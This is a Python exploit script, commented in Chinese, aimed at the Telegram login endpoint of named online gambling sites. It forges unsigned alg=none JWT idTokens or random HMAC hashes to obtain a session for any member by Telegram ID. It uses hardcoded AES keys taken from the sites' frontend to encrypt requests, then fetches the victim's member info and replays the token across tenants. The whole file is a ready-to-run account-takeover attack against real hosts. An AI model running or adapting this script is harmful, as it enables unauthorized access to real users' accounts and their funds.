#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""loginRegisterByTg 双分支未验签 -> 任意会员会话
目标: https://www.gd2bet1-vip1321.com  /  H5: https://www.n9b1b1e0b8.cc （同后端）
接口: POST /site/api/v1/user/loginRegisterByTg   (needToken:false)

用法:
  python tg_login_unsigned.py oidc <tg数字id> [site]    # 分支B：OIDC idToken alg=none（当前有效，site 默认 9037）
  python tg_login_unsigned.py hash <tg数字id> [site]    # 分支A：initData HMAC 伪随机 hash（多数租户已 6003）

依赖: pip install requests pycryptodome
说明: AES 常量来自前端公开 bundle（index-*.js / h5_main.js），非账号凭据。
"""
import base64, json, os, random, string, sys, time
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://www.gd2bet1-vip1321.com"   # 或 https://www.n9b1b1e0b8.cc
EN = "n3JLlnLZRYRhYSfI1GLLbhmLsG1NpxcC"    # url/body key
TN = "NwW22h5SeYbIqzLO"                    # url/body iv
NN = "HSWs1Sn37KRTYzexx6mU8gKxwntequrR"    # X-API-HACK-XXXXX key
RN = "P0LVP2bqTpmhecOt"                    # X-API-HACK-XXXXX iv
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"


def aes_b64(plain: bytes, key=EN, iv=TN) -> str:
    c = AES.new(key.encode(), AES.MODE_CBC, iv.encode())
    return base64.b64encode(c.encrypt(pad(plain, 16))).decode()


def aes_dec_b64(blob: str, key=EN, iv=TN) -> str:
    c = AES.new(key.encode(), AES.MODE_CBC, iv.encode())
    return unpad(c.decrypt(base64.b64decode(blob)), 16).decode()


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def jwt_alg_none(sub: str, sig: str = "") -> str:
    """关键：header alg=none + 空签名（或任意串如 AAAA），服务端只解 payload 不验签"""
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    now = int(time.time())
    p = b64u(json.dumps({
        "iss": "https://oauth.telegram.org",
        "sub": sub,
        "aud": "123456",
        "iat": now,
        "exp": now + 3600,
        "id": sub,
    }, separators=(",", ":")).encode())
    return "%s.%s.%s" % (h, p, sig)


def rnd(n=32) -> str:
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))


class Main:
    def __init__(self, base=BASE, site="1000", token=""):
        self.base = base.rstrip("/")
        self.site = str(site)
        self.token = token
        self.s = requests.Session()
        self.s.headers.update({
            "User-Agent": UA,
            "Accept": "application/json, text/plain, */*",
            "Origin": self.base,
            "Referer": self.base + "/",
        })

    def headers(self):
        hack = aes_b64(json.dumps({"tt": int(time.time() * 1000), "xx": ""},
                                  separators=(",", ":")).encode(), NN, RN)
        return {
            "X-API-HACK-XXXXX": hack,
            "X-API-VERSION": "v1.0.0",
            "X-API-UUID": rnd(32),
            "X-API-CLIENT": "web",
            "X-API-TOKEN": self.token,
            "X-Request-Id": rnd(32),
            "X-API-SITE": self.site,
            "Content-Type": "application/json;charset=UTF-8",
        }

    def post(self, path, data=None):
        ts = str(int(time.time()))
        enc_path = "/xxxx/" + aes_b64((ts + path).encode())
        body = aes_b64(json.dumps(data or {}, separators=(",", ":")).encode())
        r = self.s.post(self.base + enc_path, data=body, headers=self.headers(), timeout=30)
        out = {"http": r.status_code, "raw": r.text[:300], "path": path}
        try:
            out["json"] = json.loads(aes_dec_b64(r.text))
        except Exception as e:
            out["decrypt_error"] = repr(e)
        return out


def common_body(tg_id, idtoken=None):
    body = {
        "id": str(tg_id),
        "username": "tgfakeuser",
        "auth_date": int(time.time()),
        "hash": os.urandom(32).hex(),          # 任意 64 hex：只校验格式，不参与 HMAC
        "signature": os.urandom(16).hex(),     # 任意 20~256 字符
        "first_name": "Tg",
        "language_code": "en",
        "iCode": "",
        "rCode": "",
        "version": "1.0",
    }
    if idtoken is not None:
        body["idToken"] = idtoken
    return body


def main():
    mode = (sys.argv[1] if len(sys.argv) > 1 else "oidc").lower()
    tg_id = sys.argv[2] if len(sys.argv) > 2 else "2497042"
    site = sys.argv[3] if len(sys.argv) > 3 else ("9037" if mode == "oidc" else "1000")

    m = Main(site=site)
    if mode == "oidc":
        idt = jwt_alg_none(str(tg_id), "")     # 想看"任意签名"就传 "AAAA"
        print("[*] idToken =", idt)
        body = common_body(tg_id, idt)
    else:
        body = common_body(tg_id)

    r1 = m.post("/site/api/v1/user/loginRegisterByTg", body)
    print("[1] login ->", json.dumps(r1.get("json", r1), ensure_ascii=False)[:600])
    data = (r1.get("json") or {}).get("data") or {}
    token = data.get("token") or ""
    if not token:
        print("[!] 无 token：6003=该租户未启用TG登录；6008=格式/时间窗；解不出=AES常量或路径")
        return

    m.token = token
    print("[2] member/info ->", json.dumps(m.post("/site/api/v1/user/member/info", {"isPop": "1"}).get("json"), ensure_ascii=False)[:400])

    # 租户绑定对照：换 site 重放同一 token
    other = Main(site="1000", token=token)
    print("[3] control site=1000 ->", json.dumps(other.post("/site/api/v1/user/member/info", {"isPop": "1"}).get("json"), ensure_ascii=False)[:200])


if __name__ == "__main__":
    main()
